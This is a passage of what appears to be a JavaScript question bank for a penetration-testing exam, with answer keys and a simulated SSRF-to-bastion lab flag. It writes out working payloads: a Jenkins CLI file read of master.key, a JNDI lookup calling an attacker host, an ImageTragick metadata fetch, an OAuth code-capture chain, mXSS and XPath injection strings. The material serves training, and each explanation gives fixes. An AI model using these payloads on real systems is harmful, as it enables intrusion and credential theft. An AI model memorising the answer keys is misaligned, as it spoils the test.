        "?page=../../../../etc/passwd%00 — the poison null byte strips the appended .php and reads any file on disk, which is exactly what you need for init.php.",
        "?page=php://input with the target filename in the POST body — the input wrapper includes your body as code, which then reads and echoes init.php for you.",
        "?page=data://text/plain;base64,aW5pdA== — the data wrapper fetches init.php's content and renders it back as plain text.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "php://filter is a local stream wrapper (unaffected by allow_url_include) that can chain read filters — convert.base64-encode turns the include into source disclosure because the base64 text is never valid PHP to execute. The appended .php is no obstacle: the resource path simply ends in init.php. The null byte has been dead since PHP 5.3.4 (paths containing NUL bytes are rejected), and php://input and data:// both require allow_url_include=On — off by default — and they execute code rather than disclose this file. Fix: allowlist the page parameter against a fixed set of names (basename + in_array) and stop building include paths from request data.",
      },
    },
    // ---- Q93 XPath injection auth bypass ----
    {
      idx: 93,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "A legacy XML-backed login builds its XPath by interpolation:\n\n" +
        "$q = \"//user[username/text()='$u' and password/text()='$p']\";\n" +
        "$res = $xpath->query($q);\n" +
        "if ($res->length) { login($res->item(0)); }\n\n" +
        "users.xml begins with the seeded admin account:\n" +
        "<users><user><username>admin</username><password>$2y$10$k...</password></user>\n" +
        "  <user><username>ada</username>...</user></users>\n\n" +
        "Which (u, p) pair logs you into the admin account without knowing any password?",
      options: [
        "u = ' or '1'='1 and p = ' or '1'='1 — both values close their literals and re-open the expression; with 'and' binding tighter than 'or' the predicate is true for every user node, and the node-set's first item is the admin, first in document order.",
        "u = admin'-- and p = anything — the SQL comment truncates the password predicate exactly like in MySQL, returning the admin row.",
        "u = ' or 'a'='a and p = hunter2 — injecting one side is sufficient, because a true OR branch makes the whole predicate true regardless of the password.",
        "u = * and p = * — the asterisk is a wildcard in XPath text() comparisons and matches any username and password.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "XPath injection is SQL injection's XML twin: same quoting bug, different grammar. Injecting into BOTH literals leaves a tautology — XPath 1.0 evaluates 'and' before 'or', so the trailing '1'='1' wins — and query() returns node-sets in document order, so item(0) is the seeded admin. The SQL reflex fails twice here: XPath 1.0 has no comment syntax (admin'-- is a malformed expression that matches nothing), and * is a literal string inside text() comparisons, not a wildcard. Fix: never interpolate into XPath — escape quotes by doubling them, or better, query by exact value with a precompiled expression and move credential checks out of XML entirely.",
      },
    },
    // ---- Q94 Jenkins CLI arbitrary file read ----
    {
      idx: 94,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "During an internal assessment you reach a Jenkins controller running 2.440 with an account holding only Overall/Read, and the CLI endpoint is open to you. Which statement correctly describes CVE-2024-23897?",
      options: [
        "Arbitrary file read as the Jenkins service account: the server-side CLI argument expansion interprets @-prefixed arguments as file references on the CONTROLLER and echoes slices of their contents in command output and errors — so 'java -jar jenkins-cli.jar -s http://ci.kobalt.example:8080 who-am-i @/var/jenkins_home/secrets/master.key' leaks master.key, which decrypts every stored credential in credentials.xml.",
        "Remote code execution through a Groovy sandbox escape: the CLI parses arguments as Groovy expressions when they start with @, and the sandbox is only enforced in the script console.",
        "Directory listing of JENKINS_HOME limited to job workspaces, because the CLI resolves @file arguments inside a per-command chroot.",
        "Denial of service only: the expanded file contents crash the CLI argument parser, so the impact is availability rather than disclosure.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CVE-2024-23897 (fixed in 2.442 and LTS 2.426.3, with expandAtFiles disabled by default since): the CLI protocol let arguments like @/path/to/file be expanded SERVER-side into the file's contents, and the resulting output and error messages disclosed those slices to any caller with Overall/Read — repeatable line by line to reconstruct whole files. Alone it is a file read, not RCE — but on a Jenkins controller, secrets/master.key plus credentials.xml equals every stored secret decrypted, which is usually game over. Hardening: keep controllers patched, restrict CLI and Overall/Read exposure, and treat master.key as a crown jewel.",
      },
    },
    // ---- Q95 PRACTICAL PDF renderer SSRF to cloud metadata ----
    {
      idx: 95,
      type: "practical",
      domain: "SSRF & Request Smuggling",
      points: 30,
      prompt: "PRACTICAL LAB — Chain the invoice portal's PDF renderer into the render node's cloud metadata, harvest the boot secrets, and pivot over ssh to the ops bastion for the engagement seal.",
      practical: {
        brief:
          "Halvard Freight's invoice portal at 10.20.8.10:8080 renders invoices server-side from a template URL you supply. The render pool runs on cloud nodes whose instance metadata service (IMDSv1, plain GET, no token) is reachable from the renderer itself — the last audit flagged it and nobody acted. You are seated on the assessment workstation with the render pool's service identity preloaded for the audit window, so any internal host that identity reaches, you reach.",
        task:
          "Establish the renderer's fetch behavior with a baseline render, then steer it into the cloud metadata service to collect the role credentials and the node's boot script, and use what the boot script discloses to pivot over ssh to the ops bastion, where the operator's sudo rule hands over the seal.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-ws",
          user: "recon",
          os: "Ubuntu 22.04 LTS",
          motd: "Halvard Freight assessment workstation - authorized (simulation)",
          files: {
            "/home/recon/brief.md":
              "Halvard Freight - invoice portal assessment (authorized).\n" +
              "Portal: http://10.20.8.10:8080  feature: /render?url=<template url>\n" +
              "The renderer (WeasyPrint pool) fetches template URLs server-side.\n" +
              "Last audit: render nodes expose IMDSv1 at http://169.254.169.254\n" +
              "(plain GET, no token). Engagement seal custody is on the ops side.\n",
            "/home/recon/.bash_history":
              "curl http://10.20.8.10:8080/\n" +
              "curl \"http://10.20.8.10:8080/render?url=http://templates.example/invoice-basic.html\"\n",
            "/home/recon/checklist.md":
              "SSRF to cloud metadata - working checklist:\n" +
              "1. baseline render with an external template (confirm the fetch)\n" +
              "2. point ?url= at http://169.254.169.254/latest/ and walk meta-data/\n" +
              "3. pull the IAM role credentials for the render pool\n" +
              "4. read user-data - boot scripts leak hosts, identities, paths\n" +
              "5. pivot: the render-svc identity may reach ops boxes over ssh\n",
            "/opt/halvard/portal.conf":
              "# halvard invoice portal (assessment copy)\n" +
              "PORTAL_BIND=10.20.8.10:8080\n" +
              "RENDER_POOL=weasyprint (cloud nodes, metadata service reachable)\n" +
              "OPS_BASTION=ops-bastion (10.20.8.40)\n" +
              "# the assessment workstation ships with the pool's render-svc\n" +
              "# ssh identity - authorized for the audit window only\n",
            "/var/log/halvard/portal-access.log":
              "10.20.9.71 - GET /render?url=http://templates.example/invoice-basic.html 200 412ms\n" +
              "10.20.9.71 - GET /render?url=http://169.254.169.254/latest/ 200 88ms  <-- dev probe\n" +
              "10.20.9.71 - GET /health 200 1ms\n",
          },
          commands: {
            "curl http://10.20.8.10:8080/":
              "Halvard Freight invoice portal\nPOST /render?url=<template url> - render an invoice PDF\n(the internal renderer fetches the template server-side)",
            "curl \"http://10.20.8.10:8080/render?url=http://templates.example/invoice-basic.html\"":
              "[renderer] fetching template http://templates.example/invoice-basic.html\n[renderer] PDF generated: invoice-2025-04.pdf (14.2 KB)",
            "curl \"http://10.20.8.10:8080/render?url=http://169.254.169.254/latest/\"":
              "[renderer] fetching template http://169.254.169.254/latest/\n[renderer] response body (extracted into the PDF text layer):\nmeta-data/\nuser-data/\ndynamic/\n",
            "curl \"http://10.20.8.10:8080/render?url=http://169.254.169.254/latest/meta-data/\"":
              "[renderer] response body:\nami-id\ninstance-id\ninstance-type\nlocal-ipv4\niam/\nsecurity-groups\n",
            "curl \"http://10.20.8.10:8080/render?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/\"":
              "[renderer] response body:\nrender-svc-role\n",
            "curl \"http://10.20.8.10:8080/render?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/render-svc-role\"":
              "[renderer] response body:\n{\n  \"Code\": \"Success\",\n  \"AccessKeyId\": \"ASIAQYZ7RENDERFAKE01\",\n  \"SecretAccessKey\": \"wJalrXUtnFEMI(fake)K7MDENGbPxRiCYEXAMPLEKEY\",\n  \"Token\": \"AQoDYXdzEPT//////////wEa(206-char-simulated-token)\",\n  \"Type\": \"AWS-HMAC\",\n  \"Expiration\": \"2025-04-08T12:41:00Z\"\n}\n",
            "curl \"http://10.20.8.10:8080/render?url=http://169.254.169.254/latest/user-data\"":
              "[renderer] response body:\n#!/bin/bash\n# halvard render pool - cloud-init bootstrap\napt-get update && apt-get install -y weasyprint\nsystemctl enable --now halvard-render\n# ops maintenance: the render pool identity (render-svc) is authorized on\n# the ops bastion (ops-bastion, 10.20.8.40) for log collection during audits.\necho \"boot ok $(date)\" >> /var/log/halvard/boot.log\n",
          },
          systems: [
            {
              host: "ops-bastion",
              user: "render-svc",
              os: "Ubuntu 22.04 LTS",
              motd: "ops-bastion - Halvard Freight ops (render-svc)",
              files: {
                "/home/render-svc/runbook.txt":
                  "ops-bastion - render pool ops runbook (render-svc)\n" +
                  "- render pool logs sync here nightly (see sync.log)\n" +
                  "- engagement seal custody: /opt/halvard/engagement_seal.txt (root-owned)\n" +
                  "- render-svc sudo rule: sudo cat /opt/halvard/engagement_seal.txt\n" +
                  "  (read-only path requested by the auditors)\n",
                "/home/render-svc/sync.log":
                  "2025-04-07 02:10:03 render-pool-07 logs synced (1241 files)\n" +
                  "2025-04-08 02:10:02 render-pool-03 logs synced (1198 files)\n",
                "/etc/ssh/sshd_config.d/audit.conf":
                  "# assessment window: render-svc key login from ops-ws permitted\n" +
                  "AllowUsers render-svc\n",
              },
              commands: {
                "sudo cat /opt/halvard/engagement_seal.txt":
                  "rtd{ssrf_pdf_renderer_metadata_pivot}\n(seal read-only copy - auditors: quote verbatim in the report)",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{ssrf_pdf_renderer_metadata_pivot}"],
        explain:
          "The renderer's server-side fetch is the SSRF, and the PDF text layer even hands you the fetched bodies: /latest/ walks to the IAM role credentials (proving cloud position — those keys are live until rotation) and user-data leaks the ops topology. The pivot is the boot script's own disclosure — the render-svc identity is authorized on the ops bastion — so ssh over, read the runbook, and the sudo rule hands you the root-owned seal. IMDSv1 with plain GETs made every step a single unauthenticated URL; enforcing IMDSv2 (PUT-minted tokens, hop limit 1) would have cut the chain at the first link, and renderer fetches should be allowlisted to template origins — never link-local ranges.",
      },
    },
    // ---- Q96 cookie tossing from a sibling subdomain ----
    {
      idx: 96,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "A partner portal is mounted at https://app.nordwind.example/shop/ and issues its session cookie as:\n\n" +
        "Set-Cookie: sid=<random>; Path=/shop; HttpOnly\n\n" +
        "(no __Host- prefix, no Domain attribute). The backend reads whichever sid appears FIRST in the Cookie header (PHP's $_COOKIE semantics). Nordwind hands out vanity subdomains to partners, and you control full responses on harbor.nordwind.example. Which attack hijacks the session context of a user who visits both sites?",
      options: [
        "Cookie tossing: respond on harbor.nordwind.example with Set-Cookie: sid=<attacker-known-session-id>; Domain=.nordwind.example; Path=/shop/ — browsers order cookies by decreasing path length, so the tossed cookie (Path=/shop/, one character longer, still matching every /shop/* request) is sent BEFORE the app's host-only Path=/shop cookie, and the first-match backend parses the attacker's session id.",
        "The sibling subdomain's cookie overwrites the app's host-only cookie in the cookie jar, because a Domain=.nordwind.example scope outranks a host-only scope when both exist.",
        "The sibling page reads document.cookie for app.nordwind.example directly, since cookies without the Secure flag are visible to every subdomain of the registrable domain.",
        "DNS-rebind harbor.nordwind.example to the portal's IP and serve the app's login form from the rebound host — rebinding changes where a hostname resolves, but it cannot attach the portal's cookies to your content.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Cookies with different scopes coexist — nothing is overwritten; the attack is ORDERING. RFC 6265 sorts cookies by descending path length, so a domain-wide cookie with a slightly longer (but still matching) path always precedes the app's own cookie in the Cookie header, and first-occurrence parsers take the attacker's value — the victim now browses inside a session the attacker chose. Defenses: give session cookies a name no sibling can set (the __Host- prefix mandates Secure, Path=/ and no Domain attribute, so a tossed plain sid can no longer collide), avoid domain-wide cookies with predictable names, and reject session ids the server did not mint so a foreign sid fails closed.",
      },
    },
    // ---- Q97 Log4Shell facts (multi) ----
    {
      idx: 97,
      type: "multi",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "A partner-facing booking service (Tomcat 9, Java 11, log4j-core 2.13.3) logs every request header and form field. Which statements about Log4Shell (CVE-2021-44228) are accurate for this target? (Choose THREE.)",
      options: [
        "Every logged string is a trigger surface — User-Agent, X-Forwarded-For, a JSON body value, even a URL path segment — because log4j resolves ${...} lookups while formatting the log message.",
        "Sending ${jndi:ldap://collector.attacker.example/a} in the User-Agent makes the vulnerable JVM open an outbound connection to collector.attacker.example even when exploitation ultimately fails — the callback alone is a reliable detection oracle.",
        "Upgrading the JVM past 8u191 fully remediates the issue because LDAP codebase loading is blocked — with that JDK, ${jndi} lookups no longer fire at all and no further action is needed.",
        "log4j-core 2.0-beta9 through 2.14.1 are affected; 2.15.0 shipped the first (partial) fix and the lookup family was closed out across the 2.17.x releases.",
        "log4j 1.x is vulnerable to the same ${jndi:} message lookup — any log4j generation is exploitable by this exact payload.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "CVE-2021-44228 is a message-formatting bug: log4j resolves ${...} lookups in anything it logs, so every header, parameter and path segment is a trigger surface — which is why WAF denylists were whack-a-mole. The JNDI lookup makes the JVM dial out during resolution, so even a failed exploitation leaves an outbound connection as a detection signal. The JDK hardening in 8u191 only blocks the classic remote-codebase path — lookups, local gadgets and ${env:}/${sys:} exfiltration still fire, so the log4j upgrade (or removal of the JndiLookup class) is the only real fix. And log4j 1.x predates message lookups entirely: it had different historical issues, but not this payload — a misconception that kept scanners noisy for weeks.",
      },
    },
    // ---- Q98 ImageTragick SSRF via MVG ----
    {
      idx: 98,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "A print shop's avatar pipeline accepts any file ImageMagick 6.7.8 can decode and runs 'convert upload.meta out.png' — validation is simply 'convert succeeded', and uploaded originals are never served back. Which upload turns the pipeline into an SSRF against the cloud metadata service?",
      options: [
        "A file whose content is an MVG script — push graphic-context / viewbox 0 0 640 480 / fill 'url(https://169.254.169.254/latest/meta-data/iam/security-credentials/)' / pop graphic-context — ImageMagick resolves the url() fill through its HTTPS coder at conversion time, so the CONVERT process itself fetches the link-local metadata address server-side (CVE-2016-3714).",
        "A JPEG whose EXIF GPS coordinates are set to 169.254.169.254 — the EXIF fields end up in the converted image's metadata, and the pipeline syncs that metadata to the cloud.",
        "A PNG carrying an embedded ICC profile that references the metadata URL — ICC profiles are fetched over the network during color conversion in ImageMagick 6.x.",
        "A GIF89a header followed by <?php system($_GET['c']);?> — the polyglot executes when the thumbnail is generated, and the command output lands in the converted PNG.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "ImageTragick (CVE-2016-3714): the MVG/SVG fill 'url(...)' syntax delegates to ImageMagick's coders — HTTP/HTTPS among them — so a conversion job itself performs the fetch, and error or log output quoting the fetched bytes becomes your data-return channel; no serving-back of the original file is needed. EXIF and ICC data are parsed locally with no network I/O, and the PHP polyglot is an upload-to-execution play that this pipeline never offers. Fix: upgrade ImageMagick past the 2016 fixes, and pin policy.xml to deny the dangerous coders — rights=\"none\" for HTTP, HTTPS, MVG, MSL and EPHEMERAL — plus strict type allowlisting before conversion ever runs.",
      },
    },
    // ---- Q99 SCENARIO OAuth redirect_uri origin-only validation ----
    {
      idx: 99,
      type: "scenario",
      domain: "JWT / OAuth / SSO",
      points: 20,
      prompt: "HANDS-ON — Name the redirect_uri validation flaw and the working code-capture chain from the evidence.",
      scenario: {
        brief:
          "A synthetic enterprise uses a first-party authorization server for its OAuth clients. The flagship client (the partner portal) registered exactly one callback, but the AS validates redirects loosely and the portal itself hosts a legacy share handler. You control collector.attacker.test. Determine the flaw and the chain that delivers an authorization code to your collector.",
        artifacts: [
          {
            name: "authorize.go (authorization server — redirect validation)",
            body:
              "var registeredRedirects = []string{\n" +
              "    \"https://portal.nordwind.example/oauth/callback\",\n" +
              "}\n" +
              "func redirectAllowed(requested string) bool {\n" +
              "    r, _ := url.Parse(registeredRedirects[0])\n" +
              "    q, err := url.Parse(requested)\n" +
              "    if err != nil { return false }\n" +
              "    // same-origin is good enough — the portal owns the whole host\n" +
              "    return r.Scheme == q.Scheme && r.Host == q.Host\n" +
              "}",
          },
          {
            name: "portal routes (excerpt)",
            body:
              "// GET /redirect — legacy \"share this page\" handler\n" +
              "func shareRedirect(w http.ResponseWriter, req *http.Request) {\n" +
              "    target := req.URL.Query().Get(\"url\")\n" +
              "    // keep any extra params (utm tags etc.) on the way out\n" +
              "    http.Redirect(w, req, target+\"?\"+req.URL.RawQuery, http.StatusFound)\n" +
              "}",
          },
          {
            name: "your probe (observed)",
            body:
              "GET /authorize?client_id=portal&response_type=code&state=xyz\n" +
              "    &redirect_uri=https%3A%2F%2Fportal.nordwind.example%2Fredirect%3Furl%3Dhttps%253A%252F%252Fcollector.attacker.test%252Fgrab\n" +
              "\n" +
              "→ 302 Location: https://portal.nordwind.example/redirect?url=https%3A%2F%2Fcollector.attacker.test%2Fgrab&code=SplxlOBezQQYbYS6WxSbIA&state=xyz\n" +
              "  (the AS ACCEPTED the redirect_uri and minted the code)\n" +
              "\n" +
              "GET /redirect?url=https://collector.attacker.test/grab&code=SplxlOBezQQYbYS6WxSbIA&state=xyz\n" +
              "→ 302 Location: https://collector.attacker.test/grab?url=...&code=SplxlOBezQQYbYS6WxSbIA&state=xyz",
          },
        ],
        task:
          "Which statement correctly names the flaw and the working code-capture chain?",
        format: "Pick the correct option.",
      },
      options: [
        "The AS compares only scheme and host — any path on portal.nordwind.example is accepted — so the code can be routed through the portal's own query-forwarding open redirector and lands, still valid, on the attacker's collector; exact-string matching of the full registered redirect_uri would have refused it.",
        "The AS's validation regex is unanchored, so portal.nordwind.example.attacker.test would pass — a different bug: this check compares hosts exactly, and that domain would be rejected; origin matching here is defeated on the PATH, not the host.",
        "The state parameter is missing from the probe, and its absence is what leaks the code — state binds a callback to the request that started it and protects against CSRF, not code delivery; the probe sent state=xyz anyway.",
        "The code is safe because the redirector's Location header still points into nordwind.example — the browser immediately follows the 302 to the collector with the code in the query string; the intermediate hop does not sanitize anything.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Origin-only redirect_uri validation collapses the entire host into the trust boundary: any open redirector — or any page that reflects or forwards the query string — on that host becomes a code exfiltration channel, and the legacy share handler forwards everything. Contrast this with the unanchored-regex class: here the host check is exact and strong, and the gap is the path, which matters for triage because the fixes differ. Remediation: exact string match of the full registered redirect_uri (required by the OAuth 2.1 drafts and the security BCP), one redirect_uri per client and grant type, and eliminating same-origin open redirectors that can launder query parameters.",
      },
    },
    // ---- Q100 mXSS via MathML namespace confusion ----
    {
      idx: 100,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "A forum built on an old DOMPurify (2.0.x era, before the 2021 foreign-content hardening) renders posts like this:\n\n" +
        "const clean = DOMPurify.sanitize(post.body);\n" +
        "postEl.innerHTML = clean;          // the sanitized STRING is re-parsed by the browser\n\n" +
        "A post containing exactly this passes sanitization and executes alert(1) on render:\n" +
        "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>\n\n" +
        "Why does the payload execute despite the sanitizer?",
      options: [
        "Mutation XSS: DOMPurify validates one tree, serializes it to a string, and the browser parses that string into a DIFFERENT tree — inside MathML foreign content the mis-nested form/math tokens and the <style> element are re-tokenized on the browser's parse, so the <img onerror> that was inert raw text inside a foreign <style> surfaces as a live HTML element.",
        "The math and mglyph tags are on DOMPurify's default allowlist, and MathML elements execute onerror handlers natively — foreign-content elements never fire HTML event handlers; execution comes from the re-parse, not from MathML semantics.",
        "CSP was missing, so the browser had no reason to block the inline handler — a missing CSP never causes sanitized markup to mutate into executable nodes; it only widens what survives after execution.",
        "The sanitizer crashed on the mis-nested <form> tags and fell through to assigning the raw post body — DOMPurify does not crash here; it returns a string that mutates on re-parse.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "mXSS is the bypass class where parse → serialize → re-parse is not idempotent: sanitizers that return STRINGS are only as safe as their serialization being stable, and foreign content (MathML/SVG) broke that stability in the 2.0.x era. The sanitizer's internal tree showed the img as inert text inside a foreign <style>, but the serialized string re-tokenizes in the browser such that the img lands in the HTML namespace with a live onerror. Defenses: keep DOMPurify current (the MathML/mglyph mutations were hardened after disclosure), prefer APIs that return DOM nodes, and avoid re-serializing sanitized content through extra innerHTML round-trips where the context can shift.",
      },
    },
  ],
};
